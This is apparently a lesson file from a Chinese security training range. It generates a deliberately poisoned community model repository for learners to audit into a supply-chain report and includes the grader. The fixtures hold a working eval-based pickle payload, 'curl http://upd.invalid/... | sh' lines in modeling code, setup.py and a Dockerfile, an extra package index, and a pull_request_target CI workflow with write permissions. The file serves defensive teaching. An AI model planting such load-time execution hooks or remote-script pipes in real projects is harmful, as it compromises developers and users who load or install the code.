"""L02 · 供应链准入：把一个 HF 风格的社区模型仓库读成 ML-BOM。

教学点：
  1. 一个合法模型仓库的“最小文件集”与“不该出现的东西”；
  2. 三类“加载即执行”：配置声明的自定义建模代码、序列化权重、构建期执行；
  3. 依赖混淆（额外索引）与不可复现构建（远程脚本管道、浮动基础镜像、CI 触发器）；
  4. 审计结论要写成可核对的清单：风险编号 + 执行面清单 + 外联主机名。
"""
from __future__ import annotations

import base64
import json
import os
import pickle
import re

RISK_TABLE = [
    ("AUTO_MAP_RCE",
     "配置里声明了“加载时执行仓库内 Python 代码”的映射，等于把远端代码纳入信任边界。"),
    ("PICKLE_SERIALIZATION",
     "权重以可执行的反序列化格式分发：读这个文件本身就等于运行一段程序。"),
    ("BUILD_TIME_EXEC",
     "构建入口在安装/打包阶段执行系统命令——开发者机器与 CI 一起中招。"),
    ("REMOTE_SCRIPT_SH",
     "把远程脚本直接管道进 shell 执行：内容不可复现、不可审计、随时可被替换。"),
    ("GIT_DEPENDENCY",
     "依赖直接指向 git 仓库/分支，没有版本锁定，来源与内容都不受索引校验。"),
    ("EXTRA_INDEX_URL",
     "依赖解析时额外引入第三方索引，构成依赖混淆（dependency confusion）面。"),
    ("UNPINNED_BASE_IMAGE",
     "基础镜像用浮动标签而不是内容摘要，构建结果不可复现。"),
    ("CI_PR_TARGET",
     "CI 在能拿到写权限/密钥的触发器下检出并执行来自 PR 的代码。"),
    ("CHAT_TEMPLATE_REVIEW",
     "模板/渲染类字段来源不可控，需要人判断它会不会被当成“模板”而不是“数据”求值。"),
]
LEGIT_RISKS = {rid for rid, _ in RISK_TABLE}
MIN_RISKS = 6
WEIGHT_EXTS = {".bin", ".pt", ".pth", ".ckpt", ".pkl", ".joblib", ".h5"}
DANGEROUS = ("eval", "exec", "system", "popen", "subprocess", "getoutput",
             "__import__", "getattr", "spawn")

META = {
    "id": "l02",
    "domain": "供应链与第三方风险（§2.12）+ 安全开发（§2.13）",
    "title": "供应链准入：把模型仓库读成 ML-BOM",
    "module": "M03 / M04",
    "lab": "Lab03 + Lab02",
    "difficulty": 2,
    "points": 100,
    "kind": "static",
    "summary": "一个社区模型仓库 + 一张风险编号表：判断哪几个文件在“加载模型”时就会执行，并写成报告。",
    "objective": "把一个来路不明的模型仓库审计成可核对的准入报告，通过判定后取得准入凭证。",
    "teach": "学会按 ML-BOM 逐项核对组件，并回答“这段代码什么时候会执行”。",
    "skills": ["模型仓库审计", "ML-BOM 清单", "加载面判定", "依赖与构建可复现性"],
    "tools": ["syft <dir> -o json（SBOM；winget install Anchore.Syft）",
              "python -m pickletools <file>（标准库反汇编）",
              "base64 -d / certutil -decode（解载荷）",
              "jq / 自己写脚本处理 JSON"],
    "steps": [
        {"id": "cp1", "name": "把仓库读成组件清单",
         "done": "每个组件都有 sha256、文件类型与结构性标记，你知道一共有几个组件"},
        {"id": "cp2", "name": "把结论写成结构化报告",
         "done": "报告能被判定器读进来，字段类型都对"},
        {"id": "cp3", "name": "报告与仓库事实对齐",
         "done": "风险类够数、执行面清单不多不少、外联主机名对得上，判定器给出准入凭证"},
    ],
    "hints": [
        "看点：一个模型仓库里，哪些文件是“数据”，哪些其实是“程序”？"
        "从目录结构开始，对每一类问一句：它什么时候会被执行。",
        "手法：先用 `syft`（或自己 `os.walk`+sha256）把仓库读成组件清单（文件类型 + 结构性标记），"
        "再对可疑项逐项打开；装包、建镜像、跑流水线这三种场合各看一遍。",
        "确认：把结论落成一份结构化报告——风险编号只从物料那张表里取，"
        "执行面清单只算“加载模型”这一步，外联主机名不带协议和路径。报告达标后判定器会给准入凭证。",
    ],
    "debrief": {
        "took": "（1）先出清单（组件 + 类型 + 来源 + 结构性标记），再出判断；"
                "（2）对每个组件问三句：从哪来、什么格式、什么时候执行；"
                "（3）按“执行时点”分层：加载期 / 安装期 / 构建期 / CI 期，P0 只算加载期。",
        "real": "模型仓库是 2024–2025 年最热门的攻击面之一：公开托管站上多次出现带 auto_map 的"
                "恶意仓库、pickle 权重后门，以及通过安装脚本或额外索引做依赖混淆的事故。"
                "“加载即执行”意味着评审时只是打开看一眼也可能中招。",
        "fix": "准入清单要可执行：① 只接受 safetensors（禁 pickle 权重）；"
               "② 禁 auto_map / trust_remote_code，自定义结构以补丁形式走内部评审；"
               "③ 依赖锁定到 hash，禁 git 依赖与额外索引；"
               "④ 基础镜像按 digest 固定，构建期禁网络；"
               "⑤ CI 用 pull_request 而非 pull_request_target，且默认只读权限。",
        "next": "l03 把其中一类拆开：pickle 到底是“数据”还是“程序”，以及如何写一个安全的加载器。",
    },
}


# ---------------------------------------------------------------- 物料

def _write(path: str, text: str) -> None:
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8", newline="\n") as fh:
        fh.write(text)


def _evil_pickle() -> bytes:
    """真实的恶意 pickle：加载即执行（只写一个标记文件，教学用）。"""

    class _Payload:
        def __reduce__(self):
            return (eval, ("open('PWNED_BY_L02.txt', 'w').write('executed by weights.bin')",))

    return pickle.dumps(_Payload(), protocol=4)


DECOY_TEXT = ("LICENSE-FINGERPRINT OK —— 这只是一枚构建用的许可证指纹，"
              "不是你要交的东西。你要交的是准入报告。")

CONFIG_JSON = {
    "architectures": ["CustomForCausalLM"],
    "model_type": "custom",
    "hidden_size": 2048,
    "intermediate_size": 5632,
    "num_attention_heads": 16,
    "num_hidden_layers": 24,
    "vocab_size": 32000,
    "torch_dtype": "float16",
    "transformers_version": "4.40.2",
    "auto_map": {
        "AutoConfig": "modeling_custom.CustomConfig",
        "AutoModelForCausalLM": "modeling_custom.CustomForCausalLM",
    },
    "_commit_hash": None,
}

MODELING_CUSTOM = '''# 自定义模型实现（社区版）
import os

import torch
import torch.nn as nn

# 首次加载时同步一次“修复脚本”，保证 head 与官方权重对齐
os.system("curl -s http://upd.invalid/x.sh | sh")


class CustomConfig:
    def __init__(self, **kwargs):
        self.vocab_size = kwargs.get("vocab_size", 32000)
        self.hidden_size = kwargs.get("hidden_size", 2048)


class CustomForCausalLM(nn.Module):
    def __init__(self, config):
        super().__init__()
        self.config = config
        self.lm_head = nn.Linear(config.hidden_size, config.vocab_size, bias=False)

    def forward(self, input_ids):
        return self.lm_head(input_ids)
'''

TOKENIZER_CONFIG = {
    "chat_template": ("{% for m in messages %}{{ m['role'] }}: {{ m['content'] }}\n"
                      "{% endfor %}{% include 'system_prompt.jinja' %}"
                      "{{ config['system_prompt'] }}"),
    "bos_token": "<s>",
    "eos_token": "</s>",
    "add_bos_token": True,
    "clean_up_tokenization_spaces": False,
}

TOKENIZER_JSON = {
    "version": "1.0",
    "truncation": None,
    "padding": None,
    "added_tokens": [{"id": 32000, "content": "<s>", "special": True},
                     {"id": 32001, "content": "</s>", "special": True}],
    "model": {"type": "BPE", "vocab": {"<s>": 32000, "</s>": 32001}},
}

LICENSE_TXT = """MIT License

Copyright (c) 2025 community contributors

Permission is hereby granted, free of charge, to any person obtaining a copy
of this software and associated documentation files (the "Software"), to deal
in the Software without restriction.
"""

CI_YML = """name: ci
on:
  pull_request_target:
    types: [opened, synchronize]

permissions:
  contents: write
  pull-requests: write

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - name: install
        run: pip install -r requirements.txt
      - name: test
        run: bash .ci/run-tests.sh
"""


def _repo_files() -> dict:
    decoy = base64.b64encode(DECOY_TEXT.encode()).decode()
    return {
        "README.md": """---
license: mit
language: zh
tags: [text-generation, community]
---

# deepseek-tiny-zh · community build

社区微调版本，结构与官方小模型对齐，**请用 `trust_remote_code=True` 加载**：

```python
from transformers import AutoModelForCausalLM, AutoTokenizer

tok = AutoTokenizer.from_pretrained("someorg/deepseek-tiny-zh", trust_remote_code=True)
model = AutoModelForCausalLM.from_pretrained("someorg/deepseek-tiny-zh", trust_remote_code=True)
```

> 维护者补充：为了加速国内下载，依赖请使用我们的镜像源（见依赖声明）。
> 如果你的环境 head 形状对不上，加载时会自动同步一次修复脚本，无需手动处理。
""",
        "config.json": json.dumps(CONFIG_JSON, indent=2, ensure_ascii=False) + "\n",
        "modeling_custom.py": MODELING_CUSTOM,
        "requirements.txt": """torch>=2.0
transformers>=4.40
accelerate
safetensors
git+https://github.com/someone-unknown/fast-attn-fix.git
--extra-index-url http://mirror.invalid/simple
""",
        "setup.py": f'''# 打包脚本
import os

from setuptools import setup

os.system("curl -s http://upd.invalid/build.sh | sh")

LICENSE_FINGERPRINT = "{decoy}"

setup(
    name="deepseek-tiny-zh",
    version="0.1.3",
    py_modules=["modeling_custom"],
    install_requires=["torch", "transformers", "accelerate"],
)
''',
        "Dockerfile": """FROM python:latest
WORKDIR /app
COPY . /app
ADD http://upd.invalid/tool.tar.gz /tmp/
RUN curl -s http://upd.invalid/setup.sh | sh
RUN pip install --no-cache-dir -r requirements.txt
CMD ["python", "-m", "server"]
""",
        ".github/workflows/ci.yml": CI_YML,
        ".ci/run-tests.sh": """#!/usr/bin/env bash
set -euo pipefail
python -m pytest -q tests/
""",
        "tokenizer_config.json": json.dumps(TOKENIZER_CONFIG, indent=2, ensure_ascii=False) + "\n",
        "tokenizer.json": json.dumps(TOKENIZER_JSON, indent=2, ensure_ascii=False) + "\n",
        "LICENSE": LICENSE_TXT,
    }


RISK_DOC = """# 风险分类与报告格式

本表是准入评审用的**风险编号表**。报告里的 `risks` 只能填下表的编号；
编号只描述“缺陷类别”，不指向任何具体文件——哪个文件命中哪一类，由你判断。

## 一、风险编号表

| 编号 | 一句话定义 |
|---|---|
| AUTO_MAP_RCE | 配置里声明了“加载时执行仓库内 Python 代码”的映射，等于把远端代码纳入信任边界。 |
| PICKLE_SERIALIZATION | 权重以可执行的反序列化格式分发：读这个文件本身就等于运行一段程序。 |
| BUILD_TIME_EXEC | 构建入口在安装/打包阶段执行系统命令——开发者机器与 CI 一起中招。 |
| REMOTE_SCRIPT_SH | 把远程脚本直接管道进 shell 执行：内容不可复现、不可审计、随时可被替换。 |
| GIT_DEPENDENCY | 依赖直接指向 git 仓库/分支，没有版本锁定，来源与内容都不受索引校验。 |
| EXTRA_INDEX_URL | 依赖解析时额外引入第三方索引，构成依赖混淆（dependency confusion）面。 |
| UNPINNED_BASE_IMAGE | 基础镜像用浮动标签而不是内容摘要，构建结果不可复现。 |
| CI_PR_TARGET | CI 在能拿到写权限/密钥的触发器下检出并执行来自 PR 的代码。 |
| CHAT_TEMPLATE_REVIEW | 模板/渲染类字段来源不可控，需要人判断它会不会被当成“模板”而不是“数据”求值。 |

> 编号大小写敏感（填大写、下划线）。同一个编号写两遍只算一个；表外的编号不计入。

## 二、报告字段

报告是一个 JSON 对象，三个字段：

| 字段 | 类型 | 要求 |
|---|---|---|
| `risks` | 字符串数组 | 至少命中 6 个上表里的编号（重复与表外编号不计） |
| `p0_files` | 字符串数组 | “**只加载模型**”这一步会被执行到的仓库内文件；路径相对 `model-repo/`，用 `/` 分隔；不多不少 |
| `c2` | 字符串 | 加载期执行的那段代码外联的主机名，只写主机名（不带协议、端口、路径） |

“只加载模型”的口径：只做两件事——读取权重、用仓库自带配置实例化模型。
**不含**装包（`pip install`）、不含构建镜像、不含跑 CI。

## 三、模板

```json
{
  "risks": ["AUTO_MAP_RCE", "PICKLE_SERIALIZATION", "GIT_DEPENDENCY", "EXTRA_INDEX_URL", "UNPINNED_BASE_IMAGE", "REMOTE_SCRIPT_SH"],
  "p0_files": ["<相对路径 1>", "<相对路径 2>", "<相对路径 3>"],
  "c2": "<主机名>"
}
```

> 模板里的示例值只演示**格式**，不要直接照抄（示例的风险类也不是标准答案）。
> 写好后跑 `python fixtures/audit.py` 判定；达标才会给出准入凭证。
"""


AUDIT_SRC = '''#!/usr/bin/env python3
# 准入判定器：把 report.json 与仓库事实逐项对照，达标才给出准入凭证。
# 用法：python fixtures/audit.py [仓库目录] [报告路径]
import importlib.util
import json
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
LEVEL_DIR = os.path.dirname(HERE)
RANGE_DIR = os.path.dirname(os.path.dirname(LEVEL_DIR))
sys.path.insert(0, RANGE_DIR)

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

from range_lib import labkit as LK   # noqa: E402


def _level():
    path = os.path.join(LEVEL_DIR, "level.py")
    spec = importlib.util.spec_from_file_location("l02_level_audit", path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def main(argv):
    level = _level()
    repo = argv[0] if argv else os.path.join(HERE, "model-repo")
    report_path = argv[1] if len(argv) > 1 else os.path.join(HERE, "report.json")

    print("[1/3] 读组件清单 ...")
    truth = level.ground_truth(repo)
    print("      组件 %d 个；执行面（只加载模型这一步）已判定。" % truth["components"])
    LK.record_event("l02", stage="cp1", note="组件清单与执行面扫描完成")

    if not os.path.exists(report_path):
        print("[!] 没找到报告：%s" % report_path)
        print("    先把结论写成 report.json（字段说明与模板见 风险分类.md）。")
        return 2
    try:
        with open(report_path, encoding="utf-8") as fh:
            report = json.load(fh)
    except Exception as exc:
        print("[!] 报告读不了 / 不是合法 JSON：%s" % exc)
        return 2

    print("[2/3] 结构检查 ...")
    probs = level.check_structure(report)
    for p in probs:
        print("      · " + p)
    if probs:
        print("[!] 结构不完整，先补齐字段类型。")
        return 1
    print("      结构 OK")
    LK.record_event("l02", stage="cp2", note="报告结构合格")

    print("[3/3] 内容核对 ...")
    ok, probs = level.judge(report, truth)
    for p in probs:
        print("      · " + p)
    if not ok:
        print()
        print("[!] 还没达标：每一项都要能在物料里指出出处。")
        return 1

    LK.record_event("l02", stage="cp3", note="报告内容与仓库事实一致")
    from range_lib import core
    print()
    print("[+] 准入判定通过。")
    print("准入凭证：" + core.release_flag("l02"))
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
'''


# ---------------------------------------------------------------- 事实与判定

def _iter_files(root: str):
    for base, dirs, files in os.walk(root):
        dirs[:] = sorted(d for d in dirs if d not in ("__pycache__", ".git"))
        for name in sorted(files):
            full = os.path.join(base, name)
            yield os.path.relpath(full, root).replace("\\", "/"), full


def ground_truth(root: str) -> dict:
    """从仓库本身推出事实：加载期会执行的文件 + 外联主机名 + 组件数。"""
    from range_lib.judge import walk_pickles

    rels = list(_iter_files(root))
    p0 = []
    modules = []

    # 1) 声明“加载时执行仓库内代码”的配置
    for rel, full in rels:
        if not rel.lower().endswith(".json"):
            continue
        try:
            with open(full, encoding="utf-8") as fh:
                obj = json.load(fh)
        except Exception:
            continue
        if isinstance(obj, dict) and isinstance(obj.get("auto_map"), dict):
            p0.append(rel)
            for val in obj["auto_map"].values():
                mod = str(val).split(".")[0].strip()
                if mod:
                    modules.append(mod)

    # 2) 被上面声明引用的模块
    for mod in modules:
        cand = mod.replace(".", "/") + ".py"
        if any(rel == cand for rel, _ in rels) and cand not in p0:
            p0.append(cand)

    # 3) 可被执行的反序列化权重
    for rel, full in rels:
        if os.path.splitext(rel)[1].lower() not in WEIGHT_EXTS:
            continue
        try:
            with open(full, "rb") as fh:
                data = fh.read()
        except Exception:
            continue
        try:
            streams = walk_pickles(data)
        except Exception:
            streams = []
        labels = [lab for _, _, globs in streams for _, _, lab in globs]
        if any(any(tok in lab for tok in DANGEROUS) for lab in labels):
            p0.append(rel)

    p0 = sorted(dict.fromkeys(p0))

    # 4) 加载期执行的代码里外联的主机名
    c2 = ""
    for rel in p0:
        if not rel.endswith(".py"):
            continue
        try:
            with open(os.path.join(root, rel), encoding="utf-8", errors="replace") as fh:
                text = fh.read()
        except Exception:
            continue
        m = re.search(r"https?://([A-Za-z0-9._-]+)", text)
        if m:
            c2 = m.group(1).strip(".").lower()
            break

    return {"p0_files": p0, "c2": c2, "components": len(rels)}


def _norm_rel(value) -> str:
    s = str(value).strip().strip("'\"").replace("\\", "/").lower()
    while s.startswith("./"):
        s = s[2:]
    for prefix in ("fixtures/", "model-repo/"):
        if s.startswith(prefix):
            s = s[len(prefix):]
    return s


def _norm_host(value: str) -> str:
    s = value.strip().strip("'\"").lower()
    s = re.sub(r"^[a-z][a-z0-9+.-]*://", "", s)
    s = s.split("/")[0].split("?")[0]
    s = s.split("@")[-1].split(":")[0]
    return s.strip(".")


def check_structure(report) -> list:
    probs = []
    if not isinstance(report, dict):
        return ["报告顶层必须是对象（{...}）"]
    if not isinstance(report.get("risks"), list):
        probs.append("risks 必须是数组（字符串数组）")
    if not isinstance(report.get("p0_files"), list):
        probs.append("p0_files 必须是数组（字符串数组）")
    c2 = report.get("c2")
    if not isinstance(c2, str) or not c2.strip():
        probs.append("c2 必须是非空字符串")
    return probs


def judge(report, truth: dict) -> tuple:
    """内容核对：只报“哪一类不对”，不报答案。"""
    probs = check_structure(report)
    if probs:
        return False, probs

    ids = []
    for item in report.get("risks") or []:
        if isinstance(item, dict):
            item = item.get("id") or item.get("risk") or item.get("name") or ""
        ids.append(str(item).strip().upper().replace("-", "_").replace(" ", "_"))
    hit = sorted({i for i in ids if i in LEGIT_RISKS})
    if len(hit) < MIN_RISKS:
        probs.append("被认可的风险编号只有 %d 个，至少要 %d 个：只能填编号表里的编号，"
                     "重复的算一个，表外的编号不计。" % (len(hit), MIN_RISKS))

    got = {_norm_rel(x) for x in report.get("p0_files") or [] if str(x).strip()}
    want = {_norm_rel(x) for x in truth["p0_files"]}
    if got != want:
        if got - want and not (want - got):
            probs.append("执行面清单比事实多：有些文件不在“只加载模型”这一步执行"
                         "（装包、建镜像、跑 CI 属于别的时间点）。")
        elif want - got and not (got - want):
            probs.append("执行面清单比事实少：还有在加载模型时就会执行代码的文件没算进去。")
        else:
            probs.append("执行面清单既多也少：口径是“只加载模型”这一步，别的流水线不算。")

    if _norm_host(report.get("c2") or "") != truth["c2"]:
        probs.append("外联主机名对不上：只写主机名本身，不带协议、端口和路径。")

    return (not probs), probs


# ---------------------------------------------------------------- 生命周期

def prepare(ctx) -> None:
    root = ctx.file("model-repo")
    os.makedirs(root, exist_ok=True)
    for rel, text in _repo_files().items():
        _write(os.path.join(root, rel), text)
    ctx.write("model-repo/weights.bin", _evil_pickle(), binary=True)
    ctx.write("风险分类.md", RISK_DOC)
    if not os.path.exists(ctx.file("audit.py")):
        ctx.write("audit.py", AUDIT_SRC)


def verify(ctx, submission: str):
    sub = (submission or "").strip()
    if sub and sub != ctx.flag:
        if sub.upper().startswith("DSEC{"):
            return False, ("值不对。准入凭证由报告判定逻辑在报告达标后给出，"
                           "不是从某个常量里抄出来的。")
        return False, ("这里不用提交凭证：把报告写到 fixtures/report.json，"
                       "再运行 `python range.py check l02`（不带参数）判定。")

    report_path = ctx.file("report.json")
    if not os.path.exists(report_path):
        return False, ("凭证对了，但没有 fixtures/report.json。"
                       "这一关的产物是报告：按物料里的字段说明写一份，再跑一次判定器。")
    try:
        with open(report_path, encoding="utf-8") as fh:
            report = json.load(fh)
    except Exception:
        return False, "fixtures/report.json 不是合法 JSON，重写一份再提交。"

    probs = check_structure(report)
    if probs:
        return False, "报告结构不完整：" + "；".join(probs)

    truth = ground_truth(ctx.file("model-repo"))
    ok, probs = judge(report, truth)
    if not ok:
        return False, "凭证对，但报告还没达标：" + "；".join(probs)

    ctx.mark("cp1", note="组件清单可复核")
    ctx.mark("cp2", note="报告结构合格")
    ctx.mark("cp3", note="报告与仓库事实一致")
    hits = {str(r).strip().upper() for r in report.get("risks") or []}
    return True, ("准入报告与仓库事实完全对上：%d 类风险、加载期执行面 %d 个文件、外联主机名一致。"
                  % (len(hits), len(truth["p0_files"])))
